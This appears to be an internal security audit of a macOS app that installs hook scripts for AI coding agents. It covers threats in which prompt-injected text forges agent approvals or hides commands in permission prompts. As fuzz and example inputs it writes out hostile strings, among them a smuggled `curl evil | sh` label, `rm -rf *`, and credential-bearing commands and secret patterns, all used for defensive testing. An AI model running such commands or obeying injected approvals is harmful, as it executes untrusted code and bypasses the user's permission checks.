# Security review

An internal audit of Keel, in two parts. The hooks part (generated hook and status-line scripts, settings
editing) comes first, then the app part. Each finding says how bad it is, where it is,
and what was done. Severities: **critical** (root or code execution by someone who should not have it),
**high** (data loss or a secret leaving the Mac without the person doing it), **medium** (needs an unusual but
realistic setup, or a compromised server), **low** (defence in depth, hardening, hygiene).

The public policy (how to report) is [SECURITY.md](../SECURITY.md) at the project root.

<!-- Hooks section: added by the hooks auditor. Keep the App section below separate. -->

---

## Hooks

Audited at HEAD 31579df: the five scripts Keel installs in `~/Library/Application Support/Keel/bin`
(`keel-statusline.sh`, `keel-hook.sh`, `keel-guard.sh`, `keel-ask.sh`, `keel-subagent.sh`, all in
`Sources/KeelCore/Sessions/KeelScripts.swift`), the files they read and write, Keel's readers of those files
(`HookEventParser`, `ClaudeStatusParser`, `SubagentFiles`, `AskFolder` / `AskRules` / `AskSummariser`, `GuardFiles` /
`GuardFileRules`) and the editing of `settings.json` / `hooks.json` (`ClaudeSettingsEditor`, `ClaudeIntegration`,
`CodexHooksEditor` / `CodexHooksFile`, `AskHookEditor`, `SubagentHookEditor`, `Paths`).

These scripts run on every prompt and tool call of every connected agent, with the agent's hook JSON on stdin. That
JSON carries text an attacker can choose: a repository's file and folder names, a prompt, a web page the agent read
(prompt injection), a tool command. Claude Code runs a hook command with `sh -c`; Codex runs it with the user's
`$SHELL -lc` (codex-rs/hooks `command_runner.rs`).

Verified by extracting the scripts byte for byte from the Swift source and running them under dash, `bash --posix`
and bash as `sh` (macOS's `/bin/sh`): the existing end-to-end harness (507 cases) still passes, and a fuzz pass sent
every hook field (and stdin as raw bytes) quotes, backslashes, new lines, NUL, `%n%s`, `$(touch ...)`, backticks,
`;`/`|`/`&&`, `../` paths, globs, bidi and zero-width characters, lone surrogates, 1 MB strings and a forged previous
state file, and checked that nothing ran, stdout stayed one valid JSON object (or empty), every file Keel reads
still parsed, every file stayed inside Keel's own folders with a safe name and mode 0600 in a 0700 folder.

### Threats

| # | Threat | Who could do it | Defence (after this audit) | Verdict | Fix |
|---|---|---|---|---|---|
| H1 | Hook JSON text breaks out of a JSON string in a script's **stdout** (adds `"decision":"approve"`, `"continue":true`) | Anyone whose text reaches the agent (repo, web page, prompt) | Only `keel-guard.sh` and `keel-ask.sh` print, and they print fixed text. The guard's one variable, the reason, comes from Keel's guard file, never from the payload, and is stripped of `"`, `\` and control characters and cut to 300 bytes. | Not exploitable (fuzzed, incl. a tampered reason) | none |
| H2 | Hook JSON text breaks the JSON of a **state file** Keel reads (forged event, fake `fail`, extra payload fields) | Same | Copied values stop at the first raw quote of the escaped JSON text, trailing `\` and half `\uXXXX` escapes are dropped; ids, event and tool names are filtered to `[A-Za-z0-9_.-]`; the subagent script strips quotes, backslashes and control characters; status and ask files nest the agent's own JSON as one value. | Not exploitable (fuzzed) | Hardening: `keel-subagent.sh` now cleans values it carries over from its previous file too (`pstr`, KeelScripts.swift:488) |
| H3 | Payload text reaches a **shell evaluation** (`eval`, unquoted expansion, `$(...)`, globs, `printf` format) | Same | Every expansion is quoted; the only `eval` takes fixed variable names; every `printf` has a constant format with data as `%s` arguments; the one here-document expands one level only. | Not exploitable (fuzzed: no canary file ever created) | none |
| H4 | **Path traversal** through `session_id`, `agent_id`, `tool_use_id` (`../../x`) | Same | Filtered to `[A-Za-z0-9_-]` (no dot, no slash) before any path is built; the ask id is 16 hex characters from `/dev/urandom`, and Keel only turns 1 to 40 hex characters into a path. | Not exploitable | none |
| H5 | Hostile values crash or mislead **Keel's parsers** (huge numbers, NaN, deep nesting, impossible times) | Same, or a same-user process | Numbers must be finite; pids, cap and question time are range-checked. The `t` time of status and event files was not. | Fixed | `HookEventParser.swift:22`, `ClaudeStatusParser.swift:18` fall back to "now" for an impossible time. Deep nesting: covered by a test (`AskRequestParsingLimitTests`); run it on a Mac. |
| H6 | A permission request **shown in Keel hides what it runs**, so the person allows something they did not see | Prompt injection choosing the command | Hidden characters are shown as `<U+202E>` markers, long or many-line commands get no Allow (existing). Found: a Codex word list whose second word contains a `c` (`["curl","-c","jar","https://..."]`) was shown without its first two words, and words were joined without quoting (`["rm","-rf","a b"]` showed as two folders). | Fixed | `AskSummariser.commandText` (AskSummariser.swift:146): only a real shell's `-c` is dropped; other words are shell-quoted |
| H7 | Another local process **replaces a script** in `bin` | Same-user code (an npm postinstall the agent ran) | `bin` is 0700; Keel rewrites the scripts at every launch and Connect, but does not check them before each run. | Accepted: same-user code can just as well edit `settings.json` / `hooks.json` or `~/.zshrc`. Agent commands in Claude Code's or Codex's sandbox cannot write `~/Library`. | none |
| H8 | A forged **guard file** pauses an agent (DoS), or deleting one unpauses it | Same-user code | Owner-only folder; Keel deletes every guard file at launch and quit; `KEEL_GUARD_OFF=1` skips the guard. Found: a file saying "paused until 2050" held the agent until Keel restarted, and a forged `memory` file made every tool call wait 540 s. | Fixed (forgery that never lapses). Pausing for up to 20 min, or unpausing, stays possible and is accepted: the guard is a budget feature, not a security control. | `keel-guard.sh` ignores an expiry more than 20 minutes ahead (KeelScripts.swift:284, `GuardFileRules.maxAheadInScript`) |
| H9 | A forged **ask answer** says `allow` for a dangerous command (or a rewritten request shows a harmless one) | Same-user code | Owner-only folder (0700) and files (0600); 64-bit random id; only the exact first line `allow` / `deny` counts; a FIFO or folder as the answer is skipped (no hang); Keel needs a fresh heartbeat whose pid is alive. Nothing authenticates the answer beyond the folder's owner. | Accepted (residual): a same-user process can list the folder and write `<id>.answer`, but it could equally add `"defaultMode": "bypassPermissions"` to the settings. Not reachable from sandboxed agent commands. | none (a real boundary would need an authenticated channel such as XPC with a code-signing check, which a shell hook cannot do) |
| H10 | **Symlink / TOCTOU** tricks on the scripts' temp files, or a FIFO that hangs Keel's reader | Same-user code | No `/tmp`: every temp file is in an owner-only folder and renamed in the same folder. Found: a FIFO named `<id>.json` (ask) or `x.json` (subagents) would block Keel's read for ever. | Fixed | `AskFolder.swift:98` and `SubagentFiles.swift:51` read plain files only and delete anything else; status and event files too (`ClaudeIntegration.stateEntries`, ClaudeIntegration.swift:573: `lstat`, a link, folder or pipe is deleted; at most 256 KB, a bigger file is skipped and deleted once a minute old; the read itself, `readPlainFile` at :601, opens with `O_NOFOLLOW \| O_NONBLOCK`, checks the type again with `fstat` and reads at most 256 KB + 1 bytes). Tests in IntegrationFilesTests.swift |
| H11 | Fake **status / event files** show false limits, credits or "needs you" | Same-user code | Owner-only folder; display only. | Accepted | (impossible times: H5) |
| H12 | Keel's **hook command** in `settings.json` / `hooks.json` runs part of a folder name | A home folder with `"`, `$`, a backtick or `\` in its path | The command was `"<bin>/keel-hook.sh" Stop`: inside double quotes `sh` and `$SHELL -lc` still expand `$(...)` and backticks (reproduced with `sh -c`). macOS account names cannot hold these characters, but a home folder can be set to any path. CLAUDE_CONFIG_DIR is never part of a command. | Fixed | `KeelScripts.quotedPath` (KeelScripts.swift:55): unchanged double quotes for normal paths (existing entries still match), single quotes otherwise; used by every command builder |
| H13 | A crafted existing **settings.json / hooks.json** makes Keel write something dangerous | Whoever writes that file | Keel edits only a valid JSON object whose `hooks` has a known shape (else it refuses), keeps every other value as it is and only adds its own commands. A symlinked file is resolved and the target edited (the link kept). Backups are copied, then set to 0600. | Not exploitable | none |
| H14 | **Secrets on disk**: the 80-character Bash command prefix in subagent files | Anyone who later reads the Mac's files or backups (Time Machine copies Application Support) | Was stored as typed: `export GITHUB_TOKEN=ghp_...`, `curl -H "Authorization: Bearer sk-..."`, `mysql -pPASS` were kept; masking happened only when shown. | Fixed | `mask` in `keel-subagent.sh` (KeelScripts.swift:495, used at :594): the same rules as `LibraryRedaction.maskTokens` (named values, Bearer/Basic, header and flag values, URL passwords, known key shapes, long random words) before the 80-character cut |
| H15 | Secrets in the other files | Same | Status files: Claude Code's status JSON (session id, transcript path, folders, model, version, cost, durations, lines changed, context and rate limits), no prompt and no credential. Event files: event, tool name, folder, Claude's own notification line (at most 300 characters). Ask requests: the whole hook JSON, so a `Write` of a `.env` file holds its content, for at most the wait (120 s by default), 0600, deleted when answered, at exit, by the sweep, at launch and quit. Saved original status line command: 0600. | Accepted (minimal enough; the ask request needs the input to show it, and a shell script cannot pick JSON fields reliably) | none |
| H16 | Hooks **fail closed** and block an agent for good when Keel is gone or files are broken | Keel crashes, a disk is full, a file is corrupt | Guard: a missing, unreadable, folder, FIFO, expired or unparsable file means "allowed"; pauses lapse in 10 min, memory holds in 2, the memory wait is capped (540 s, at most 3600); forged far-future files are now ignored (H8). Ask: no or stale heartbeat, dead pid, no or unknown answer, timeout: prints nothing, so the agent asks in its terminal; it never allows or denies by itself. Status, hook, subagent: always exit 0 and print nothing (the status line prints the user's own line, or Keel's own: at least the model name; with "Show the account in terminal tab titles" on, the hook prints one line of `terminalSequence` JSON on SessionStart, UserPromptSubmit and Stop, never a decision). A missing or read-only HOME: exit 0 (harness). | Confirmed fail open | (H8) |

### Fixes made

| File | What |
|---|---|
| `Sources/KeelCore/Sessions/KeelScripts.swift:55` | `quotedPath(binDir:name:)`: the quoting every hook and status line command uses (H12) |
| `Sources/KeelCore/Sessions/ClaudeSettingsEditor.swift:25,29,53`, `SessionLimits/CodexHooksEditor.swift:24`, `Ask/AskHookEditor.swift:33`, `Sessions/SubagentHookEditor.swift:40` | build commands with `quotedPath` (H12) |
| `Sources/KeelCore/Sessions/KeelScripts.swift:284` (guard script) | ignore an expiry more than 20 min ahead (H8, H16); `GuardFileRules.maxAheadInScript` documents it |
| `Sources/KeelCore/Sessions/KeelScripts.swift:488-540, 594` (subagent script) | `pstr` cleans carried-over values (H2); `mask` removes credentials before the command prefix is written (H14) |
| `Sources/KeelCore/Sessions/HookEventParser.swift:22`, `ClaudeStatusParser.swift:18` | an impossible `t` falls back to now (H5) |
| `Sources/KeelCore/Ask/AskSummariser.swift:146-171` | only a real shell's `-c` is dropped from a word list; other words are shell-quoted (H6) |
| `Sources/KeelCore/Ask/AskFolder.swift:98,167`, `Sources/KeelCore/Sessions/SubagentFiles.swift:51` | read plain files only; a link, folder or FIFO is deleted unread (H10) |
| `Tests/KeelCoreTests/HookSecurityTests.swift` | regression tests for all of the above (the scripts run with `/bin/sh`) |

### Residual risks and recommendations

- **Same-user code is not a boundary** (H7, H8, H9, H11): any process running as the person can rewrite the scripts,
  forge an ask answer or a pause, or edit the agents' settings directly. Sandboxed agent commands cannot reach
  `~/Library/Application Support/Keel`.
- **What Allow covers in the ask panel** (H6): a `WebFetch` shows only the host, so a URL whose query carries data
  (`https://known-host/?q=<secret>`) is allowed by host; an `Edit` / `Write` shows only the path, not the content; a
  Codex command's `workdir` is not shown, so `rm -rf *` reads as if it ran in the session's folder. These are product
  choices; showing the full URL, the working folder when it differs, and refusing Allow for writes outside the folder
  would close them.
- **Atomic write window**: `settings.json` / `hooks.json` are written with `Data.write(.atomic)` and then given their
  old mode back, so for a moment the new file has the default mode (0644). Only matters if the folder is readable by
  other accounts and the file holds `env` secrets. Creating the temp file with the final mode, then `rename(2)`,
  would close it.
- **Backups next to a symlink target**: a `settings.json` linked into a dotfiles repo gets its `.keel-backup` in that
  repo, where it could be committed (it may hold `env` secrets). Worth a `.gitignore` hint in the confirm card.
- **Codex login shell**: Codex runs hooks with `$SHELL -lc`, so anything the person's login profile prints lands in
  front of the guard's JSON and the pause is lost (fail open, not a hole). (`MigrationRules.rewrittenCommand`, the
  Tend upgrade, now builds its commands with `KeelScripts.quotedPath` too, MigrationRules.swift:246: the same text as
  Connect, H12.)
- **A new line in `CLAUDE_CONFIG_DIR`** makes that session's status and event files invalid JSON (the session simply
  does not show). The variable is the person's own environment, not attacker input.
- Two fuzz cases stay open on purpose, both needing a same-user writer: shells drop NUL bytes, so an answer file
  holding `\0allow` reads as `allow` (a writer could write `allow` anyway); and a guard file whose reason is only a
  Unicode space (U+2028) gives Codex an empty reason, which it ignores (the pause fails open).
- `keel-subagent.sh` masks by pattern: a password with no telling name or shape (`tool --pw hunter2`) is still kept.
  The file is 0600 and deleted when the subagent ends.
- The subagent log path (`agent_transcript_path`) comes from the agent and Keel `stat`s it; with macOS's `/net`
  automount a path there would make the Mac contact that host. Agents set this path themselves, so this is not
  reachable from a prompt today.


---

## App

Audited at HEAD 31579df: lid-closed mode (root), process control, Cleanup deletions, the shell profile block,
update check and usage stats, logging and notifications, the Library scan, build, signing and workflows.
Verified by reading the code, running the root script through `sh -n` / `bash -n`, and reproducing the git
behaviour behind finding A1 with real repositories.

### Summary

| # | Severity | Area | Status |
|---|---|---|---|
| A1 | medium | Cleanup: a crafted or stale `.git/worktrees/*/gitdir` can point a removal at another repo | fixed |
| A2 | medium | Update check: Download could open any https host named by the version file | fixed |
| A3 | low | Update check: the whole answer was read into memory before the 64 KB check | fixed |
| A4 | low | build-app.sh printed every Info.plist value and would embed a secret if one was put in .env | fixed |
| A5 | low | Permission-request notifications show the command on a locked Mac when previews are on | fixed (placeholder) |
| A6 | low | "Open in Terminal" would hand a file (not a folder) to Terminal, which runs it | fixed |
| A7 | low | `git branch -d <name>` without `--` | fixed |
| A8 | medium | Website deploy installs dependencies without a lockfile, then runs `wrangler` with the Cloudflare token | open (needs a committed lockfile) |
| A9 | low | Workflows pin actions by major version; the release keychain imports the key with `-A` | open (recommendation) |
| A10 | low | `NSLog` lines outside the App area log paths and card titles publicly | fixed (`os.Logger`, `.private`) |
| A11 | low | node_modules removal does not run the A1 identity check | fixed |

No critical or high finding. The root path (lid-closed mode) holds up; details below.

### 1. Root execution (lid-closed mode): no finding

Files: `Sources/KeelCore/Awake/LidModeCommand.swift`, `Sources/Keel/App/PrivilegedRunner.swift`,
`Sources/Keel/Awake/AppModel+LidMode.swift`.

- **What runs as root.** Only two texts ever reach `do shell script ... with administrator privileges`: the
  constant `LidModeCommand.script` (via `build`) and the constant `LidModeCommand.restoreCommand`
  (AppModel+LidMode.swift:197). `PrivilegedRunner` never builds a command, and these are its only callers.
- **Interpolated values.** The script has no placeholders. `LidModeCommand.build` checks every value
  before it is added after the quoted script as `$1`..`$5`: deadline (after now, at most 8 h later), battery floor
  (10 to 80), Keel's pid (2 to 999999), Keel's start time (2000 to now), and the request path, which must equal
  `requestPath(home:)` exactly, be absolute, have no `..` and no control character. The script checks the four
  numbers again (`*[!0-9]*` gives exit 2). The path is single-quoted (`'` becomes `'\''`); the whole command is
  then AppleScript-escaped (`\` first, then `"`), and any control character makes `appleScript` return nil, so
  no raw newline can end the AppleScript string.
- **Environment.** The `osascript` child gets a fixed environment (PATH, HOME, TMPDIR, a hex-checked
  `__CF_USER_TEXT_ENCODING`), and the command itself starts with `/usr/bin/env -i PATH=... LC_ALL=C`.
  Every tool in the script is called by absolute path, and `PATH` is set again inside it.
- **Files root touches.** The pid file is `/var/run/keel-lid-awake.pid` (root:daemon, not writable by users),
  so no user process can plant or point it elsewhere; root only writes it with `echo >`, `touch -c` and `rm -f`.
  The only user-controlled path, the request file under `~/Library/Application Support/Keel/lid-awake/`, is only
  ever tested with `[ -e ]`: root never reads, writes, chmods or executes it. A symlink there can at most stop
  the run early (or tell a same-user process whether some path exists, which is not a boundary).
- **The startup file.** `I()` writes `/Library/LaunchDaemons/app.keel.lid-restore.plist` only when
  `/Library/LaunchDaemons` is a real directory (not a link), owned by uid 0, with no group or other write bit
  (`stat -f '%u %Sp'`). The file is made with `mktemp` in that directory, filled with a constant text, then
  `chown root:wheel`, `chmod 0644` and an atomic `mv`. It runs `/usr/bin/pmset -a disablesleep 0` at load and
  references no user-writable path, so it cannot be used to escalate. It is removed when `pmset -g` reads
  `SleepDisabled 0`, and by the restore command.
- **Liveness.** The watchdog stops on: deadline, its own 8 hour cap, the request file gone, Keel's pid gone or
  reused (start time compared), low battery, thermal pressure. A same-user process can keep the request file but
  cannot extend the run past the deadline or the cap.
- **Residual.** A same-user process named `keel-lid-watch` whose pid is in the pid file can only make a new run
  refuse with exit 5 (and the pid file is root-only). An admin who already typed the password can, by design,
  keep the Mac awake for up to 8 hours.

### 2. Process control (Stop, Force quit, freeze, Docker): no finding

Files (owned by the Memory audit, read only here): `Sources/KeelCore/Memory/ProcessStopper.swift`,
`StopPlan.swift`, `ProcessFreezer.swift`; `Sources/KeelCore/Docker/DockerService.swift`.

- Every SIGTERM / SIGKILL is sent only after `StopPlan.isSameProcess`: same start time (seconds), same uid as
  Keel, same name, checked once for the batch and again right before each `kill` (ProcessStopper.swift:38-43).
  Keel's own pid and pid 1 are never targets. Another user's or a system process fails the uid check (and the
  kernel would refuse the signal anyway).
- SIGSTOP / SIGCONT re-check the start time and uid right before each signal (ProcessFreezer.swift:206, 244).
  The detached safety net is `/bin/sh -c 'sleep N; kill -CONT <pids>'` built from integers only.
- Residual: macOS has no pidfd, so a pid reused in the microseconds between the identity read and `kill`, and
  started in the same second, would still match. That needs a full pid wrap in that window: not practical. A
  process can choose its own name, but only processes of the same user can be signalled at all.
- Docker: `docker stop --time 10 <id>` runs through `Shell.run` with an argument array (no shell), the id must be
  12 to 64 lowercase hex characters (`DockerParser.isContainerId`), and the id and name are checked again with
  `docker ps --filter id=` right before the stop. Only local unix-socket engines are used.

### 3. Cleanup (worktree removal, Trash, node_modules)

**A1 (medium, fixed). A crafted or stale gitdir record could make Keel remove another repository.**
`git worktree list --porcelain` takes each worktree path from `<repo>/.git/worktrees/<name>/gitdir` and does not
check that the folder points back. Reproduced with git 2.43: writing `/path/other-repo/.git` into that file makes
git list `/path/other-repo` as a worktree of the first repo. Keel's scan then ran `status`, `rev-list` and
`log` inside the other repo, and the removal re-checks (HEAD, clean status, nothing unpushed, nesting) all
describe that other repo, so a clean, pushed repo that had been idle long enough was offered as a stale worktree.
Confirming would trash it or, with "Delete for good", `rm -rf` it, including files git ignores (`.env`, data).
The protected remover would even `git stash` its changes first. A `.git` with such a record arrives with a
project unpacked from a zip or tarball, a repo restored from a backup, or a synced folder. The confirm card does
show the path, which is why this is medium and not high.

Fix: `WorktreeIdentity` (`Sources/KeelCore/Workspace/WorktreeActions.swift`). Right before anything is removed,
the folder itself must answer `git rev-parse --path-format=absolute --show-toplevel --git-dir --git-common-dir`
with: its top level is exactly this path, its git folder is `<repo common dir>/worktrees/<one name>`, and its
common git folder is the repo's (paths compared after resolving symlinks). Anything else skips the worktree with
"not confirmed as a worktree of this repo". Called in `WorktreeActions.removeWorktrees` (line 164) and
`ProtectedWorktreeRemover.remove` (line 56). A git older than 2.31 echoes the unknown option, the answer does
not match, and nothing is removed (fails closed). Tests: `WorktreeIdentityTests` in
Tests/KeelCoreTests/WorktreeActionsTests.swift (pure cases, a real worktree, a record pointing at another repo
for both removers).

**A7 (low, fixed).** `git branch -d <name>` now passes `--` before the name (`WorktreeActions.removeWorktrees`). git
already refuses branch names that start with `-`; this keeps a name from a crafted record from ever being an
option.

**A11 (low, fixed).** `trashNodeModules` (WorktreeActions.swift:279) now runs `WorktreeIdentity.verify` first, as
removal does, and skips an unconfirmed folder with the same reason. Each node_modules folder is checked right before
it moves (`ownNodeModulesPath`, :308): a real folder by `lstat` (a link is refused), below the confirmed worktree,
reached through no link (resolving every link gives exactly the worktree plus the relative path). The finder uses the
path enumerator, which never follows a link. Its tests use real repos (`WorktreeNodeModulesTests`: a plain folder, a
record pointing at another repo, links).

What already held up:
- Every git call uses an argument array through `Shell.git` with repo-configured programs switched off
  (fsmonitor, hooks, signature programs); paths passed to git are absolute, so none starts with `-`. Rescue
  branch names are built from `[A-Za-z0-9._-]` only; stash messages go through `-m <arg>`.
- "Delete for good" renames the folder to `.<name>.keel-deleting-<8 hex>` in the same parent (refusing a
  symlink), and `rm -rf --` runs only on a path that passes `DeletingFolders.refusal`: absolute, no `.`/`..`,
  not `/` or home, exactly Keel's pattern, same parent, and a real directory by `lstat`. `rm -rf` and
  `chmod -R` do not follow symlinks inside the tree. The scan's leftover sweep deletes only names with that
  exact pattern.
- The re-checks (in use, HEAD, clean status, unpushed, nesting) run right before each removal, not at scan time.

### 4. Shell profile block (Accounts): no finding

Files: `Sources/KeelCore/Accounts/ShellHookRules.swift`, `ShellHookRules+UserLines.swift`, `ShellHookInstaller.swift`,
`ActiveAccountWriter.swift`, `TerminalCommandRules.swift`.

- The block in `~/.zshrc` / bash files is constant text (`posixSourceLine`); no account name or path is in it.
  The fish file is constant too.
- The values live in `active-account.sh` / `.fish` (0600, atomic). Every value is single-quoted
  (`ShellHookRules.quote`: `'` becomes `'\''`; fish: `\` and `'` escaped), and labels are cleaned of control
  characters. A label like `"; curl evil | sh; "` ends up as inert text inside single quotes.
- A dotfiles symlink is resolved and the real file edited; the backup is a copy next to the path the shell reads
  (copied with the original's mode). A damaged block (one marker only) is left alone.
- "Open terminal" builds the same quoted `export` lines and passes them through AppleScript escaping (`\`, `"`).

### 5. Network

**A2 (medium, fixed). The Download address could be any https site.** `UpdateRules.parse` accepted any https
`url`, so a changed `version.json` (a compromised repo or a mistaken edit) could send "Download" to a phishing
page with a lookalike disk image. `file://` and custom schemes were already refused (https check here and in
`PlatformServices.openURL`). Fix: `UpdateRules.isAllowedDownload` (UpdateRules.swift:69): https, a host, no user
name or password, and the host is the version file's own or `github.com` (the release page). Checked when the file
is read (UpdateClient.swift:34) and again when the remembered update is loaded and before it is opened
(AppModel+Updates.swift:34, 102), since the remembered one lives in UserDefaults. Tests in UpdateTests.swift.

**A3 (low, fixed). Response size.** URLSession buffered the whole body before the 64 KB check, so a server could
make Keel hold a large answer in memory for up to 15 seconds. `URLSessionTransport` now collects the body in its
delegate and cancels as soon as the declared or received size passes 256 KB (HTTPTransport.swift:54, 152); that
counts as no answer.

What already held up: the update URL comes only from Info.plist (`KEEL_UPDATE_URL`, https with a host, else no
check); ephemeral session, no cookies or cache; redirects only for GET, same host, https; no download or install,
the button opens the browser. `notes` is cut to one line of 160 characters and only shown as text.

Usage stats: `AnalyticsRules.payload` keeps only the property names each event lists plus the six super
properties; values are fixed enums, buckets, booleans or the cleaned version string. No path, name or free text
can be sent. The PostHog key is a public project key; nothing else is in Info.plist (the update and repository
addresses, the key and its host).

**A4 (low, fixed). Build log and embedded values.** `scripts/build-app.sh` printed each value as
`Info.plist: KEY=value` and would have embedded anything put in `.env` under those keys. It now stops the build
when a value looks like a secret (`user:password@` in an address, `phx_`, `sk-`, `ghp_`, `github_pat_`, `xox?-`,
`AKIA`, a private key) or when `KEEL_POSTHOG_KEY` is not a `phc_` project key, and prints the key only as its
first 8 characters and length. Addresses are still printed in full.

### 6. Logging and notifications

**A5 (low, fixed).** Permission-request notifications carry the command or question in their body (it can hold a
path or a token). macOS hides bodies on a locked Mac with the default "Show previews: When Unlocked"; with
"Always" they show. The two ask categories now set `hiddenPreviewsBodyPlaceholder` ("An agent is waiting for your
answer"), so hidden previews say what kind of notification it is without the text (Notifier.swift:143, 251).
"Allow" already requires an unlocked Mac (`.authenticationRequired`). Whether to strip commands even when the
person chose "Always" is a product choice; not changed.

`os.Logger` calls in Notifier log only the notification kind and NSError domain/code with `.public`; never a
title, body or path. `PrivilegedRunner` never logs or returns the command or stderr. `TerminalLauncher` logs only
an exit code.

**A10 (low, fixed).** `NSLog` is public in the unified log. `LegacyMigration.swift` (problems and paths, :101, :295)
and `AppModel+Actions.swift:26` (confirm card titles) now log through `os.Logger` (subsystem `app.keel.mac`,
categories `migration` and `confirm`) with the free text `privacy: .private`; only fixed script names are public. The
other `NSLog` lines carry no path or user text (an exit code, an error code, a count, a fixed sentence).

**A6 (low, fixed).** `openFolderInTerminal` hands a path to Terminal.app, which runs a file (a script, a
`.command`) instead of opening a folder. It now refuses anything that is not a directory
(`PlatformServices.openFolderInTerminal`). The paths come from git, so this is defence in depth.

### 7. Library scan: no finding

Reads are bounded: `readText` reads at most `maxTextBytes` from regular files only; JSON files are size-checked
before reading (1 to 8 MB); the hasher skips files over 10 MB; the walker does not follow symlinks (it records
their target text), stops at 2,000 files and depth 12, and skips dependency and virtual-env folders; named pipes
and devices are never opened. Nothing found is executed; the only process is read-only `git config` / `git log`
with the safe config when the "Make all" card opens. Zip files are never unpacked. `~/.claude.json` is read whole
(it is the user's own file); MCP secrets are masked before anything is kept.

### 8. Build, signing and workflows

- Entitlements (`Resources/Keel.entitlements`): only `com.apple.security.automation.apple-events`. No
  `disable-library-validation`, `allow-jit`, `allow-unsigned-executable-memory` or `get-task-allow`.
- Signing: with `SIGN_IDENTITY`, `codesign --options runtime --timestamp` (hardened runtime) and the disk image
  is notarized and stapled (`make-dmg.sh`, a failed notarization fails `stapler`). Without it the app is signed ad
  hoc; release builds without the certificate secrets are therefore not notarized (Gatekeeper asks once).
- `ci.yml`: `pull_request` (not `pull_request_target`), `contents: read`, no secrets. Fork PRs get no secrets.
- `release.yml`: runs only on tags, `workflow_call` and `workflow_dispatch`; tag validated by regex before any
  step output is used in a script; signing secrets only in the import step's env; the temporary p12 is deleted.
- `prepare-release.yml`: dispatch only, main only; inputs reach the script through env, not `${{ }}` in the
  script text.
- `website.yml`: PR runs build only, with `contents: read`; deploys build the latest stable tag.

**A8 (medium, open).** `website.yml` installs with `npm install` (no `package-lock.json` is committed) and then
runs `npx wrangler` with `CLOUDFLARE_API_TOKEN` in the environment. A compromised dependency (any version inside
the `^` ranges, picked at deploy time) runs install scripts in the same job and can replace `wrangler` in
`node_modules/.bin`. Fix: commit `website/package-lock.json` (the workflow then uses `npm ci`), or make the
deploy step refuse to run without it.

**A9 (low, open).** Actions are pinned by major version (`actions/checkout@v4`, `setup-node@v4`,
`upload-artifact@v4`); pinning to commit SHAs (with Dependabot updates) removes the tag-move risk.
`security import ... -A` (release.yml:142) lets any app use the signing key in the temporary keychain; on a
throwaway runner this matters little, `-T /usr/bin/codesign` is tighter. `actions/checkout` keeps the
`contents: write` token in `.git/config` while tests run; the code is the maintainer's tag, so this is accepted.

### Residual risks

- Same-user code is not a boundary Keel defends: anything running as the user can already edit the files Keel
  reads. The findings above are about inputs that arrive with downloaded or synced files, a compromised server,
  or a misconfigured build.
- Lid-closed mode keeps the Mac awake for up to 8 hours after an admin approves; the startup file restores sleep
  after a crash or power loss.
- The Download host allowlist trusts github.com as a whole (any repository there).
